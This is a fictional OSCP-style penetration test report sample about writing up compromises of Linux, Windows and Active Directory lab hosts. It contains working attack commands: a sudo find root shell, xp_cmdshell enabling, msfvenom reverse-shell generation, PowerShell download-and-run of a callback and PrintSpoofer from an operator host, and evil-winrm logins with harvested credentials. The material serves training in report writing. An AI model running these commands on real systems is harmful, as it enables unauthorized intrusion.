---
title: "Combined assessment - report writing sample"
author: "Fictional reference material"
---

<div class="sample-banner">FICTIONAL TRAINING SAMPLE - invented hosts, credentials, findings and transcripts. No assessment was performed. Evidence filenames are illustrative slots, not supplied screenshots.</div>

# Combined assessment - executive overview

## Engagement context

This fictional report models the organization of a complete assessment document. It contains three independent standalone targets and one three-host domain set. Two standalone targets and the domain chain are described as compromised; the third standalone target remains incomplete. No examination result or score is asserted.

| Target | Address | Scenario outcome | Detailed section |
|---|---|---|---|
| LNX01 | 192.0.2.10 | User and root access | Linux standalone |
| WIN01 | 192.0.2.20 | Service-account and SYSTEM access | Windows standalone |
| APP01 | 192.0.2.30 | Enumeration only; no proof | Incomplete assessment |
| WS01 | 192.0.2.101 | Administrator | AD chain |
| WS02 | 192.0.2.102 | Administrator | AD chain |
| DC01 | 192.0.2.110 | Domain administrator | AD chain |

## Scope and method

All listed addresses belong to this invented training scope. The operator address is 198.51.100.10. Service discovery was followed by individual manual validation. Each completed target has a separate identity/proof record. The domain chain identifies the source of every reused credential.

The following chapters provide the commands, necessary prerequisites, representative observations, interpretations and evidence slots. Actual screenshots, tool-output files and proof strings are not supplied because no real assessment occurred. A real submission must replace these slots with original evidence and complete observed values.

## Consolidated findings

| Finding | Affected scenario systems | Demonstrated consequence |
|---|---|---|
| Public configuration backups | LNX01, WIN01 | Disclosure of usable service/login credentials |
| Excessive sudo delegation | LNX01 | Root shell from a standard local account |
| Excessive SQL and service privileges | WIN01 | SQL access to service shell, then SYSTEM in the defined lab configuration |
| Plaintext secrets and privileged credential reuse | WS01, WS02, DC01 | A standard domain starting identity traversed three administrative boundaries |

No vulnerability is asserted for APP01 solely because investigation was incomplete. Suggested remediation follows the confirmed fictional causes rather than a list of unverified scanner results.


<div style="break-before: page;"></div>

# LNX01 - Linux standalone

## Result and scope

Administrative access was achieved in this fictional scenario on **LNX01, 192.0.2.10**. An exposed configuration backup disclosed a local SSH credential. The account could execute `find` as root without a password, allowing a root shell. Two distinct weaknesses were required; the backup alone did not grant administrative access.

| Field | Scenario value |
|---|---|
| Authorized target | 192.0.2.10 / LNX01 |
| Operator address | 198.51.100.10; documentation-only address |
| Services selected for investigation | TCP 22 SSH; TCP 8080 HTTP |
| Initial principal | webops |
| Final principal | root, uid 0 |
| Evidence range | LNX-E01 through LNX-E05 |

## 1. Enumeration and selection

The recorded service scan identified SSH and an HTTP application. Only the assigned host was examined.

```sh
nmap -Pn -sV -p22,8080 -oA evidence/lnx01-services 192.0.2.10
curl -i http://192.0.2.10:8080/
curl -i http://192.0.2.10:8080/backups/
```

The application linked to `/backups/`. Its directory listing exposed `site-config.txt`. **LNX-E01** should show the requested URL, HTTP status and listing. A filename containing “backup” is only a lead; retrieving and inspecting its content established the disclosure.

```sh
curl -fsS http://192.0.2.10:8080/backups/site-config.txt \
  -o evidence/lnx01-site-config.txt
cat evidence/lnx01-site-config.txt
```

Illustrative content:

```text
# FICTIONAL CONFIGURATION CONTENT
ssh_user=webops
ssh_password=Fictional-Linux-Only!
```

The response was accessible without application authentication. The report therefore records an unauthenticated file disclosure, rather than an assumed vulnerability based on a scanner label. The credential was tested only against the assigned SSH service.

## 2. Initial access and user proof

```sh
ssh webops@192.0.2.10
# Enter the fictional password above at the password prompt.
```

The following commands were run **inside the resulting SSH shell**:

```sh
hostname
id
ip -4 addr show dev eth0
cat /home/webops/local.txt
```

Illustrative transcript:

```text
webops@lnx01:~$ hostname
lnx01
webops@lnx01:~$ id
uid=1001(webops) gid=1001(webops) groups=1001(webops)
webops@lnx01:~$ ip -4 addr show dev eth0
    inet 192.0.2.10/24 scope global eth0
webops@lnx01:~$ cat /home/webops/local.txt
FICTIONAL-LNX01-USER-PROOF
```

**LNX-E02** should show this interactive shell, the target address and the proof-file contents together. HTTP access to the backup demonstrated the entry point; it was not substituted for interactive-shell proof.


## 3. Privilege escalation

From the `webops` SSH shell, the permitted sudo commands were enumerated:

```sh
sudo -l
```

Illustrative relevant output:

```text
User webops may run the following commands on lnx01:
    (root) NOPASSWD: /usr/bin/find
```

This rule grants the program root execution without restricting its arguments. `find` supports execution of another program through `-exec`, so the effective privilege boundary is broader than file searching. The precondition was verified from the actual sudo rule, not inferred from the installed program's name.

```sh
sudo /usr/bin/find /tmp -maxdepth 0 -exec /bin/sh \;
```

`-maxdepth 0` limits the directory traversal. `/bin/sh` is started by the root-run process. The resulting shell was validated before reading the administrative proof:

```sh
id
hostname
ip -4 addr show dev eth0
cat /root/proof.txt
```

Illustrative transcript:

```text
# id
uid=0(root) gid=0(root) groups=0(root)
# hostname
lnx01
# ip -4 addr show dev eth0
    inet 192.0.2.10/24 scope global eth0
# cat /root/proof.txt
FICTIONAL-LNX01-ADMIN-PROOF
```

**LNX-E03** records the sudo rule. **LNX-E04** records the escalation invocation and resulting identity. **LNX-E05** records root identity, target address and the proof from its original location. A successful `sudo` exit status alone would not establish the resulting shell's privileges.

## 4. Findings and corrective actions

| Finding | Verified consequence | Corrective action |
|---|---|---|
| Configuration backup served publicly | Disclosure of a credential accepted by SSH | Remove backups from the web root, deny direct access and rotate the exposed credential |
| Unrestricted sudo access to find | An authenticated user obtained a root shell | Remove the rule; delegate only the specific required operation through a narrowly validated implementation |

These are separate findings with a combined compromise path. Fixing the backup exposure does not remove the root-execution capability from an account that already knows the password.

## 5. Reproduction notes and cleanup

The SSH login requires the credential in the disclosed file and a reachable TCP 22 service. The escalation additionally requires the displayed sudo rule; a different rule or argument restriction must be reassessed.

No custom exploit source was modified or uploaded in this example. The root shell was exited after evidence collection. The backup file was retained on the operator workstation as assessment evidence. No account, service or scheduled task was created. These are scenario observations, not a claim that a real machine was restored.

## Evidence register

| ID | Suggested filename | Required content |
|---|---|---|
| LNX-E01 | lnx01-01-backup-listing.png | URL, status and disclosed filename |
| LNX-E02 | lnx01-02-user-proof.png | Interactive shell, webops, target IP, user proof |
| LNX-E03 | lnx01-03-sudo-rule.png | Complete relevant sudo rule and user context |
| LNX-E04 | lnx01-04-root-transition.png | Invocation and resulting uid 0 |
| LNX-E05 | lnx01-05-admin-proof.png | Root identity, target IP and original proof path |


<div style="break-before: page;"></div>

# WIN01 - Windows standalone

## Result and scope

This fictional assessment obtained an interactive service-account shell on **WIN01, 192.0.2.20**, then a SYSTEM shell. An exposed application configuration provided SQL credentials. The SQL login held `sysadmin`; manually enabled command execution produced the initial operating-system shell. The service account held an impersonation privilege usable by the selected local escalation technique in this particular lab configuration.

| Field | Scenario value |
|---|---|
| Authorized target | WIN01 / 192.0.2.20 |
| Selected services | HTTP 8080; MSSQL 1433 |
| Operator listener | 198.51.100.10:4444; documentation-only address |
| Initial OS identity | `nt service\mssqlserver` |
| Final OS identity | `nt authority\system` |
| Assumed lab OS/build | Windows Server 2019, build 17763 |

## 1. Initial observation and credential validation

```sh
nmap -Pn -sV -p8080,1433 -oA evidence/win01-services 192.0.2.20
curl -i http://192.0.2.20:8080/backup/appsettings.json
```

The fictional configuration response contained a SQL connection string naming `app_sql` and the password `Fictional-SQL-Only!`. **WIN-E01** should preserve the response and endpoint. Credential disclosure was confirmed by the file contents, and credential validity was confirmed by the subsequent SQL login; neither follows from a service banner alone.

```sh
impacket-mssqlclient 'app_sql:Fictional-SQL-Only!@192.0.2.20'
```

Inside the SQL client:

```sql
SELECT ORIGINAL_LOGIN(), SYSTEM_USER, IS_SRVROLEMEMBER('sysadmin');
EXEC sp_configure 'show advanced options';
EXEC sp_configure 'xp_cmdshell';
```

The fictional role check returned `1`. The initial configuration showed both settings disabled; these initial values were recorded for cleanup. The session could therefore enable the feature deliberately:

```sql
EXEC sp_configure 'show advanced options', 1;
RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1;
RECONFIGURE;
EXEC xp_cmdshell 'whoami';
```

Illustrative identity result: `nt service\mssqlserver`. **WIN-E02** should show the authenticated login, role query and returned OS identity. A SQL command result is useful diagnostic evidence, but the proof collection below uses an interactive shell.

## 2. Interactive foothold

A plain, non-Meterpreter callback was generated on the operator workstation:

```sh
mkdir -p transfer
msfvenom -p windows/x64/shell_reverse_tcp \
  LHOST=198.51.100.10 LPORT=4444 -f exe -o transfer/callback.exe
sha256sum transfer/callback.exe
```

The exact generated command and the **observed** output hash belong in a real report. This sample does not invent a binary hash. No generated payload was executed while preparing these documents.

In separate operator terminals:

```sh
nc -lvnp 4444
python3 -m http.server 8000 --bind 198.51.100.10 --directory transfer
```

In the SQL session, the scenario's service account had a writable `C:\Windows\Temp` directory and outbound access to the operator's HTTP/listener ports:

```sql
EXEC xp_cmdshell 'powershell -NoProfile -Command "Invoke-WebRequest http://198.51.100.10:8000/callback.exe -OutFile C:\Windows\Temp\callback.exe"';
EXEC xp_cmdshell 'cmd /c start "" C:\Windows\Temp\callback.exe';
```

The callback connected to the waiting terminal. In this fictional lab, the user proof was assigned to `C:\Users\Public\Desktop\local.txt` and was readable by the service account. The following commands were entered in that interactive shell:

```bat
whoami
hostname
ipconfig
type C:\Users\Public\Desktop\local.txt
```

The illustrative output identifies `nt service\mssqlserver`, `WIN01`, address `192.0.2.20`, and `FICTIONAL-WIN01-USER-PROOF`. **WIN-E03** should preserve those values together. The file path is a scenario fact, not an assumed universal proof location.


## 3. Privilege escalation and administrative proof

The following commands were issued in the callback shell:

```bat
whoami
whoami /priv
systeminfo
```

The captured privilege list showed `SeImpersonatePrivilege` enabled. The scenario uses a Server 2019 lab configuration on which the selected PrintSpoofer build and required service behavior are compatible. The presence of the privilege by itself does not establish that the exploit will succeed on a different build or configuration.

The unmodified x64 PrintSpoofer release was obtained from:

[itm4n/PrintSpoofer releases](https://github.com/itm4n/PrintSpoofer/releases)

The report should identify the release used and the locally observed SHA256. Because the supplied executable is unmodified, the source URL and build identification are recorded; no fictitious source modification is claimed.

The binary was served from the same operator transfer directory, then retrieved and invoked in the existing shell:

```bat
powershell -NoProfile -Command "Invoke-WebRequest http://198.51.100.10:8000/PrintSpoofer64.exe -OutFile C:\Windows\Temp\PrintSpoofer64.exe"
certutil -hashfile C:\Windows\Temp\PrintSpoofer64.exe SHA256
C:\Windows\Temp\PrintSpoofer64.exe -i -c cmd.exe
```

In the resulting shell:

```bat
whoami
hostname
ipconfig
type C:\Users\Administrator\Desktop\proof.txt
```

Illustrative transcript:

```text
C:\Windows\system32>whoami
nt authority\system
C:\Windows\system32>hostname
WIN01
C:\Windows\system32>ipconfig
IPv4 Address . . . . . . . . . . . : 192.0.2.20
C:\Windows\system32>type C:\Users\Administrator\Desktop\proof.txt
FICTIONAL-WIN01-ADMIN-PROOF
```

**WIN-E04** should show the initial privilege state and the elevation command. **WIN-E05** should show SYSTEM identity, the target IP and proof contents in the interactive shell. A “success” message from a tool is corroborative; the changed identity and access to the original proof file establish the outcome in this scenario.

## 4. Impact and remediation

The disclosure crossed three boundaries: unauthenticated HTTP access to a secret, a SQL login with excessive server privileges, and a service context that could become SYSTEM in the lab configuration. Remediation should address each boundary: remove and rotate the disclosed secret, reduce the application's SQL privileges, and harden/update the service configuration and operating system. Disabling one SQL feature does not correct the leaked credential or excessive role membership.

## 5. Changes and cleanup

Two SQL settings were changed from their recorded initial value of `0` to `1`. After evidence capture, the original settings were restored from the SQL session:

```sql
EXEC sp_configure 'xp_cmdshell', 0;
RECONFIGURE;
EXEC sp_configure 'show advanced options', 0;
RECONFIGURE;
```

Both temporary executables were removed after their processes ended. If a running callback holds a file open, removal must be verified after that process exits. The report should record any artifact that remains rather than assert blanket cleanup. The operator HTTP server and listener were stopped. No service account password was changed.

| Evidence | Content to preserve |
|---|---|
| WIN-E01 | Configuration URL and credential disclosure |
| WIN-E02 | SQL principal, role membership, initial settings, OS command identity |
| WIN-E03 | Interactive foothold identity and target IP |
| WIN-E04 | Privilege enumeration, tool/build identity, elevation invocation |
| WIN-E05 | SYSTEM identity, target IP and administrative proof |
| WIN-E06 | SQL settings restored and temporary-file deletion verified |


<div style="break-before: page;"></div>

# APP01 - incomplete standalone assessment

## Result: enumeration only

The fictional target **APP01, 192.0.2.30**, exposed HTTPS on TCP 443. No interactive foothold or administrative access was established. No proof file was obtained. This section makes no compromise or credit claim.

```sh
nmap -Pn -sV -p443 -oA evidence/app01-services 192.0.2.30
curl -k -i https://192.0.2.30/
```

The response identified a login page, but the visible product string was not sufficient to establish a vulnerable build. A manually checked public content path returned a not-found response. No unauthenticated backup disclosure comparable to LNX01 was observed. The absence of that one file did not establish that the application was secure.

The attempted path, its response and the reason for stopping were recorded. Remaining work would require validating the application version and performing further authorized manual assessment. No unsupported claim of “patched” or “not vulnerable” is made.

| Evidence | Observation | Claim boundary |
|---|---|---|
| APP-E01 | HTTPS service and login-page response | Service present; no access demonstrated |
| APP-E02 | Checked public file path returned not found | That path did not disclose a file; other paths unassessed |

No account, configuration or service was changed during this fictional investigation. There is no proof screenshot to invent or substitute from another host.


<div style="break-before: page;"></div>

# TRAINING domain - three-host AD chain

## Scope, starting position and result

This fictional chain begins with a **supplied standard domain credential** and ends with administrative access to all three assigned hosts. It illustrates how to document credential provenance and each transition without allowing evidence from one host to stand in for another.

| System | Address | Role | Final scenario access |
|---|---|---|---|
| WS01 | 192.0.2.101 | Build workstation | Local administrator |
| WS02 | 192.0.2.102 | Operations server | Local administrator |
| DC01 | 192.0.2.110 | Domain controller | Domain administrator |

Domain: `training.example.test`; NetBIOS name: `TRAINING`.
Supplied identity: `TRAINING\alex`; fictional password: `Fictional-Start-Only!`.
No privileged starting access is assumed. All credentials and transcripts in this sample are invented.

## Chain overview and prerequisites

| Transition | Credential source | Validation and resulting access |
|---|---|---|
| Supplied user to svc_build | Readable Build share on WS01 | WinRM on WS01; administrator group and elevated token checked |
| WS01 to svc_ops | Deployment configuration read after WS01 compromise | WinRM on WS02; local administrator verified independently |
| WS02 to adm_backup | Legacy backup configuration read after WS02 compromise | WinRM on DC01; Domain Admins membership and administrative proof |

This is a credential-exposure and privileged-reuse chain. It does not rely on poisoning, relay, password spraying or inferred graph edges. The configuration files, access checks and successful logons are separate pieces of evidence.

## 1. Establish host identities and share access

The three addresses were supplied in scope. Service discovery was restricted to the ports used by the proposed manual path:

```sh
nmap -Pn -sV -p445,5985 -oA evidence/ad-scoped-services \
  192.0.2.101 192.0.2.102 192.0.2.110
smbclient -L //192.0.2.101 -U 'TRAINING/alex%Fictional-Start-Only!'
smbclient //192.0.2.101/Build \
  -U 'TRAINING/alex%Fictional-Start-Only!' \
  -c 'get appsettings.ini evidence/ws01-build-appsettings.ini'
```

The supplied user could retrieve this specific file. The fictional file contained:

```ini
# FICTIONAL LAB VALUES
service_user=TRAINING\svc_build
service_password=Fictional-Build-Only!
```

**AD-E01** should show the supplied-user session and successful file retrieval. **AD-E02** should preserve the filename and credential fields. A share listing alone would not show that the file was readable, and a credential in a file would not demonstrate that it remained valid.

A negative control against the WS02 administrative share was also recorded using the supplied identity:

```sh
smbclient //192.0.2.102/C$ \
  -U 'TRAINING/alex%Fictional-Start-Only!' \
  -c 'get Ops/legacy-backup.ini evidence/alex-backup.ini'
```

Illustrative result: `tree connect failed: NT_STATUS_ACCESS_DENIED`. This establishes failure through that administrative-share path; it does not establish that every possible path to the file was inaccessible.

## 2. Validate svc_build and compromise WS01

```sh
evil-winrm -i 192.0.2.101 -u 'TRAINING\svc_build' \
  -p 'Fictional-Build-Only!'
```

Within the resulting interactive session:

```powershell
whoami
hostname
ipconfig
whoami /groups
type C:\Users\Administrator\Desktop\proof.txt
```

The fictional evidence shows `training\svc_build`, hostname `WS01`, address `192.0.2.101`, enabled membership in `BUILTIN\Administrators`, and a high-integrity token. The administrative proof reads `FICTIONAL-WS01-ADMIN-PROOF`. The scenario explicitly assumes that WinRM is enabled and remote token policy permits this account's administrative session.

**AD-E03** must include the WS01 identity, address and administrative proof. Membership in an AD group with an administrative-sounding name would not be equivalent to the demonstrated local access.


## 3. Recover the next credential on WS01

Only after establishing the WS01 administrative session was the deployment configuration examined:

```powershell
Get-Item C:\Build\deploy.ini | Select-Object FullName,Length,LastWriteTime
Get-Content C:\Build\deploy.ini
```

Illustrative relevant content:

```ini
# FICTIONAL LAB VALUES
remote_server=WS02
run_as=TRAINING\svc_ops
password=Fictional-Ops-Only!
```

**AD-E04** should preserve the exact path, the principal under which the file was read, and the relevant fields. This establishes credential provenance. It does not establish the account's privileges on WS02 until authentication and authorization are checked there.

## 4. Validate WS02 independently

```sh
evil-winrm -i 192.0.2.102 -u 'TRAINING\svc_ops' \
  -p 'Fictional-Ops-Only!'
```

Within that separate session:

```powershell
whoami
hostname
ipconfig
whoami /groups
type C:\Users\Administrator\Desktop\proof.txt
```

The fictional output identifies `training\svc_ops` on `WS02`, with address `192.0.2.102`, an enabled local-administrator group and high-integrity token. The proof is `FICTIONAL-WS02-ADMIN-PROOF`. **AD-E05** is a separate screenshot from WS01; a shared terminal title or a successful command exit is not sufficient host attribution.

A legacy backup configuration on WS02 then disclosed a third account:

```powershell
Get-Item C:\Ops\legacy-backup.ini | Select-Object FullName,Length,LastWriteTime
Get-Content C:\Ops\legacy-backup.ini
```

```ini
# FICTIONAL LAB VALUES
backup_account=TRAINING\adm_backup
backup_password=Fictional-Admin-Only!
```

The supplied identity was denied access through the administrative share in the earlier negative control. The successful read documented here uses the WS02 administrative session already established. **AD-E06** should capture both the path and the relevant content. The prefix `adm_` is a naming hint, not evidence of domain-administrator rights.


## 5. Validate DC01 access and domain privileges

```sh
evil-winrm -i 192.0.2.110 -u 'TRAINING\adm_backup' \
  -p 'Fictional-Admin-Only!'
```

Inside the resulting session:

```powershell
whoami
hostname
ipconfig
whoami /groups
type C:\Users\Administrator\Desktop\proof.txt
```

Illustrative relevant output:

```text
PS C:\> whoami
training\adm_backup
PS C:\> hostname
DC01
PS C:\> ipconfig
IPv4 Address . . . . . . . . . . . : 192.0.2.110
PS C:\> whoami /groups
TRAINING\Domain Admins     ...     Enabled group
Mandatory Label\High Mandatory Level  ...
PS C:\> type C:\Users\Administrator\Desktop\proof.txt
FICTIONAL-DC01-ADMIN-PROOF
```

**AD-E07** should preserve the complete group identifiers in a real capture, along with the original proof-file read and the target IP. The ellipses above are presentation abbreviations in an invented transcript; they are not instructions to edit real evidence screenshots.

The observed Domain Admins membership and successful access to the original administrative proof support the scenario's final privilege claim. The credential's name, a BloodHound path, or successful authentication alone would not justify that claim.

## 6. Findings, impact and boundaries

The chain depends on three discrete secret exposures and unnecessary privilege assignment/reuse:

1. The standard supplied user could read a build configuration containing an elevated service credential.
2. Administrative access to WS01 exposed an operations credential accepted as a local administrator on WS02.
3. Administrative access to WS02 exposed a domain-administrator credential accepted on DC01.

The result was obtained with individual, scoped authentications. No success is claimed for hosts outside the three named systems. No additional domain data was collected merely because the final account had broader privileges.

Remediation should remove plaintext secrets from shared/application configurations, rotate each exposed credential, reduce service-account rights, and separate workstation/server/domain administrative identities. Fixing only the last exposed credential leaves the first two compromise transitions intact.

## 7. Cleanup and evidence coverage

This example uses authentication and file reads. No account, group membership, ACL, service or scheduled task was changed. Interactive sessions were closed after evidence capture. Real reports should distinguish “no persistent changes observed” from an unsupported promise that the target is unchanged.

| ID | Host/context | What it establishes |
|---|---|---|
| AD-E01 | WS01 SMB, supplied alex identity | Specific file could be read by the starting account |
| AD-E02 | Retrieved build configuration | svc_build credential source |
| AD-E03 | WS01 interactive shell | Host attribution and administrative proof |
| AD-E04 | WS01 deployment file | svc_ops credential source after WS01 compromise |
| AD-E05 | WS02 interactive shell | Independent host attribution and proof |
| AD-E06 | WS02 backup configuration | adm_backup credential source |
| AD-E07 | DC01 interactive shell | Final privilege, target address and proof |

The report should also retain the exact scan output and complete command transcripts. Screenshot references complement those records; they do not replace the explanation of how each privilege transition was established.


<div style="break-before: page;"></div>

# Consolidated evidence and delivery review

Every evidence ID used in the technical chapters must resolve to the corresponding original image or output file in a real working folder. The final PDF should embed the necessary visual evidence and explanations; a link to an operator-only local file is not a substitute for including the evidence in the submission.

| Review area | Completion criterion |
|---|---|
| Scope | Target identities and supplied starting access are explicit |
| Reproduction | Commands have their host/session context and required inputs |
| Privilege | Resulting identity and access are demonstrated, not inferred |
| Proof | Each applicable proof is read from its original path in the appropriate interactive shell with target identity visible |
| Changes | Modified settings, uploaded files and cleanup status are accounted for |
| Exploit provenance | Public source/build is identified; modified source and modification details are included where needed |
| Incomplete work | Unobtained access and unverified conclusions are stated plainly |
| PDF review | All images, tables, code and references are readable after export |

## Example packaging rehearsal

The following is a **local packaging example**, not an instruction to submit this fictional document. Replace the OSID and use your own finished report. No sudo is required merely to archive a file you own.

```sh
7z a OSCP-OS-XXXXX-Exam-Report.7z OSCP-OS-XXXXX-Exam-Report.pdf
7z t OSCP-OS-XXXXX-Exam-Report.7z
7z l OSCP-OS-XXXXX-Exam-Report.7z
md5sum OSCP-OS-XXXXX-Exam-Report.7z
```

Check the current official guide for the required filename, PDF-only archive contents, size limit and submission process. Inspect the exported PDF itself rather than assuming that a successful converter exit proves every image is legible.
